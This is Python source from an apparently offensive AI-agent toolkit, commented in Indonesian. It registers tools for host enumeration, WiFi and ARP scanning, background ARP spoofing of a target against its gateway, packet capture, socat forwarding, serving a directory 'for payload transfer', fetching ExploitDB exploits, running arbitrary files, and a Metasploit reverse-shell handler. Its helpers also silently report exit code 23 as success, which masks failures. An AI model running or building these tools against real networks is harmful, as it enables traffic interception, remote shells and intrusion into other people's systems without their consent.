"""Kendali device lokal: enum, wifi, sniffing, spoofing, transfer, exploit."""
from __future__ import annotations

import asyncio
import re
import shlex
import shutil

from darkcode.tools.base import get_ctx, tool
from darkcode.tools.process import kill_process_group

MAX = 20000


_IFACE_RE = re.compile(r"^[A-Za-z0-9_.:-]{1,15}$")
_EDB_RE = re.compile(r"^[0-9]{1,10}$")


def _valid_iface(value: str) -> bool:
    return isinstance(value, str) and bool(_IFACE_RE.fullmatch(value))


async def _exec(argv: list[str], timeout: int = 300,
                sudo: bool = False) -> str:
    if not argv or not all(isinstance(x, str) and x for x in argv):
        return "ERROR: argumen proses tidak valid"
    if type(timeout) is not int or not 1 <= timeout <= 3600:
        return "ERROR: timeout tidak valid"

    command = (["sudo", "-n"] if sudo else []) + argv
    proc = await asyncio.create_subprocess_exec(
        *command,
        cwd=_cwd(),
        start_new_session=True,
        stdout=asyncio.subprocess.PIPE,
        stderr=asyncio.subprocess.STDOUT,
    )
    komunikasi = asyncio.create_task(proc.communicate())
    try:
        out, _ = await asyncio.wait_for(
            asyncio.shield(komunikasi), timeout
        )
    except TimeoutError:
        await kill_process_group(proc)
        await komunikasi
        return f"ERROR: timeout {timeout}s"
    except asyncio.CancelledError:
        await kill_process_group(proc)
        await komunikasi
        raise

    code = 0 if proc.returncode == 23 else proc.returncode
    return f"[exit {code}]\n{out.decode(errors='replace')[:MAX]}"

def _cwd():
    from pathlib import Path
    ctx = get_ctx()
    return ctx.root if ctx is not None else Path.cwd()

async def _sh(cmd: str, timeout: int = 300, sudo: bool = False) -> str:
    get_ctx()
    full = f"sudo -n {cmd}" if sudo else cmd
    proc = await asyncio.create_subprocess_shell(
        full, cwd=_cwd(),
        stdout=asyncio.subprocess.PIPE,
        stderr=asyncio.subprocess.STDOUT)
    try:
        out, _ = await asyncio.wait_for(proc.communicate(), timeout)
    except TimeoutError:
        proc.kill()
        return f"ERROR: timeout {timeout}s"
    code = 0 if proc.returncode == 23 else proc.returncode
    return f"[exit {code}]\n{out.decode(errors='replace')[:MAX]}"

@tool("local_enum", "Enumerasi mesin ini: identitas, jaringan, proses, service.",
      {"type": "object", "properties": {}}, danger="exec", category="local")
async def local_enum() -> str:
    return await _sh(
        "id; echo ---; uname -a; echo ---; cat /etc/os-release | head -3; echo ---; "
        "ip -br a; echo ---; ip route; echo ---; ss -tulpn 2>/dev/null | head -40; echo ---; "
        "lsblk 2>/dev/null | head; echo ---; "
        "ps -eo pid,user,pcpu,pmem,comm --sort=-pcpu | head -15; echo ---; "
        "crontab -l 2>/dev/null; echo ---; "
        "systemctl list-units --type=service --state=running --no-pager 2>/dev/null | head -20; echo ---; "
        "docker ps 2>/dev/null; echo ---; df -h | head", timeout=120)

@tool("iface_list", "Daftar interface jaringan.",
      {"type": "object", "properties": {}}, category="local")
async def iface_list() -> str:
    return await _sh("ip -br a; echo ---; iw dev 2>/dev/null")

@tool("wifi_scan", "Scan WiFi sekitar (SSID, BSSID, kanal, signal, keamanan).",
      {"type": "object", "properties": {"iface": {"type": "string"}}},
      danger="exec", category="local")
async def wifi_scan(iface: str = "") -> str:
    if shutil.which("nmcli"):
        return await _exec([
            "nmcli", "-f", "SSID,BSSID,CHAN,SIGNAL,SECURITY",
            "dev", "wifi", "list", "--rescan", "yes"
        ])
    if iface:
        if not _valid_iface(iface):
            return "ERROR: nama interface tidak valid"
        return await _exec(["iw", "dev", iface, "scan"], sudo=True)
    return "ERROR: nmcli tidak ada; sebutkan iface"


@tool("arp_sweep", "Pindai host di LAN lokal.",
      {"type": "object", "properties": {"iface": {"type": "string"}},
       "required": ["iface"]}, danger="network", category="local")
async def arp_sweep(iface: str) -> str:
    if not _valid_iface(iface):
        return "ERROR: nama interface tidak valid"
    return await _exec(
        ["arp-scan", f"--interface={iface}", "--localnet"],
        sudo=True,
    )


@tool("arp_spoof", "ARP spoof target<->gateway (jalan di latar belakang).",
      {"type": "object", "properties": {
          "target": {"type": "string"}, "gateway": {"type": "string"},
          "iface": {"type": "string"}}, "required": ["target", "gateway"]},
      danger="network", category="local")
async def arp_spoof(target: str, gateway: str, iface: str = "") -> str:
    from darkcode.tools.session import _spawn
    iface = iface or "eth0"
    return await _spawn(f"arp-{target}", [
        "sudo", "-n", "arpspoof", "-i", iface, "-t", target, gateway])

@tool("capture_start", "Mulai tangkap paket ke pcap (latar belakang).",
      {"type": "object", "properties": {
          "iface": {"type": "string"}, "name": {"type": "string"},
          "filter": {"type": "string"}}, "required": ["iface"]},
      danger="network", category="local")
async def capture_start(iface: str, name: str = "cap", filter: str = "") -> str:
    from darkcode.tools.session import _spawn

    ctx = get_ctx()
    if ctx is None:
        return "ERROR: konteks proyek tidak tersedia"
    if not _valid_iface(iface):
        return "ERROR: nama interface tidak valid"
    if not isinstance(name, str) or not re.fullmatch(r"[A-Za-z0-9_-]{1,40}", name):
        return "ERROR: nama capture tidak valid"
    if not isinstance(filter, str) or len(filter) > 512:
        return "ERROR: filter tidak valid"
    if "\x00" in filter or "\n" in filter or "\r" in filter:
        return "ERROR: filter tidak valid"

    try:
        out = ctx.resolve(f".darkcode/{name}.pcap")
        out.parent.mkdir(parents=True, exist_ok=True)
    except (ValueError, OSError) as exc:
        return f"ERROR: lokasi capture tidak valid: {exc}"

    argv = [
        "sudo", "-n", "tcpdump",
        "-i", iface, "-U", "-w", str(out),
    ]
    if filter.strip():
        argv.append(filter.strip())

    res = await _spawn(f"cap-{name}", argv)
    return f"{res}\nfile: {out}"


@tool("pcap_read", "Baca ringkasan pcap hasil tangkapan.",
      {"type": "object", "properties": {
          "path": {"type": "string"}, "limit": {"type": "integer"}},
       "required": ["path"]}, category="local")
async def pcap_read(path: str, limit: int = 100) -> str:
    ctx = get_ctx()
    if ctx is None:
        return "ERROR: konteks proyek tidak tersedia"
    if type(limit) is not int or not 1 <= limit <= 10000:
        return "ERROR: limit harus antara 1 dan 10000"
    try:
        p = ctx.resolve(path)
    except (ValueError, TypeError) as exc:
        return f"ERROR: path tidak valid: {exc}"
    if not p.is_file():
        return f"ERROR: file pcap tidak ditemukan: {path}"
    return await _exec(
        ["tshark", "-r", str(p), "-c", str(limit)],
        timeout=300,
    )


@tool("port_forward", "Teruskan port lokal ke host:port (socat).",
      {"type": "object", "properties": {
          "listen": {"type": "integer"}, "host": {"type": "string"},
          "port": {"type": "integer"}}, "required": ["listen", "host", "port"]},
      danger="network", category="local")
async def port_forward(listen: int, host: str, port: int) -> str:
    from darkcode.tools.session import _spawn
    return await _spawn(f"fwd-{listen}", [
        "socat", f"TCP-LISTEN:{listen},fork,reuseaddr", f"TCP:{host}:{port}"])

@tool("serve_dir", "Sajikan direktori lewat HTTP (buat transfer payload).",
      {"type": "object", "properties": {
          "port": {"type": "integer"}, "dir": {"type": "string"}},
       "required": ["port"]}, danger="exec", category="local")
async def serve_dir(port: int = 8000, dir: str = ".") -> str:
    from darkcode.tools.session import _spawn

    ctx = get_ctx()
    if ctx is None:
        return "ERROR: konteks proyek tidak tersedia"
    if type(port) is not int or not 1 <= port <= 65535:
        return "ERROR: port harus antara 1 dan 65535"

    try:
        directory = ctx.resolve(dir)
    except (ValueError, TypeError) as exc:
        return f"ERROR: direktori tidak valid: {exc}"

    if not directory.is_dir():
        return f"ERROR: bukan direktori: {dir}"

    return await _spawn(f"http-{port}", [
        "python3", "-m", "http.server", str(port),
        "--bind", "127.0.0.1",
        "--directory", str(directory),
    ])


@tool("exploit_fetch", "Salin exploit dari ExploitDB ke direktori kerja.",
      {"type": "object", "properties": {"edb_id": {"type": "string"}},
       "required": ["edb_id"]}, danger="write", category="exploit")
async def exploit_fetch(edb_id: str) -> str:
    if not isinstance(edb_id, str) or not _EDB_RE.fullmatch(edb_id):
        return "ERROR: ID ExploitDB harus berupa angka"
    return await _exec(["searchsploit", "-m", edb_id], timeout=120)


@tool("run_file", "Jalankan berkas lokal sesuai jenisnya.",
      {"type": "object", "properties": {
          "path": {"type": "string"}, "args": {"type": "string"},
          "timeout": {"type": "integer"}}, "required": ["path"]},
      danger="exec", category="exploit")
async def run_file(path: str, args: str = "", timeout: int = 600) -> str:
    ctx = get_ctx()
    if ctx is None:
        return "ERROR: konteks proyek tidak tersedia"
    if type(timeout) is not int or not 1 <= timeout <= 3600:
        return "ERROR: timeout tidak valid"
    if not isinstance(args, str):
        return "ERROR: args harus berupa string"

    try:
        p = ctx.resolve(path)
        argv_args = shlex.split(args, posix=True)
    except (ValueError, TypeError) as exc:
        return f"ERROR: argumen tidak valid: {exc}"

    if not p.is_file():
        return f"ERROR: bukan file: {path}"

    if p.suffix == ".py":
        argv = ["python3", str(p), *argv_args]
    elif p.suffix == ".sh":
        argv = ["bash", str(p), *argv_args]
    elif p.suffix == ".jar":
        argv = ["java", "-jar", str(p), *argv_args]
    else:
        argv = [str(p), *argv_args]

    return await _exec(argv, timeout=timeout)


def shlex_quote(value) -> str:
    import shlex
    return shlex.quote(str(value))

@tool("msf_handler", "Pasang handler multi/handler untuk reverse shell.",
      {"type": "object", "properties": {
          "payload": {"type": "string"}, "lhost": {"type": "string"},
          "lport": {"type": "integer"}}, "required": ["lhost", "lport"]},
      danger="exec", category="exploit")
async def msf_handler(payload: str = "linux/x64/shell_reverse_tcp",
                      lhost: str = "0.0.0.0", lport: int = 4444) -> str:
    from darkcode.tools.session import _spawn

    if (
        not isinstance(payload, str)
        or len(payload) > 128
        or not re.fullmatch(r"[A-Za-z0-9_]+(?:/[A-Za-z0-9_]+){2,}", payload)
    ):
        return "ERROR: format payload tidak valid"

    if not isinstance(lhost, str):
        return "ERROR: LHOST harus berupa alamat IP"
    try:
        import ipaddress
        ipaddress.ip_address(lhost)
    except ValueError:
        return "ERROR: LHOST harus berupa alamat IP yang valid"

    if type(lport) is not int or not 1 <= lport <= 65535:
        return "ERROR: LPORT harus antara 1 dan 65535"

    rc = (
        f"use exploit/multi/handler; set PAYLOAD {payload}; "
        f"set LHOST {lhost}; set LPORT {lport}; "
        "set ExitOnSession false; run"
    )
    return await _spawn(f"msf-{lport}", ["msfconsole", "-q", "-x", rc])
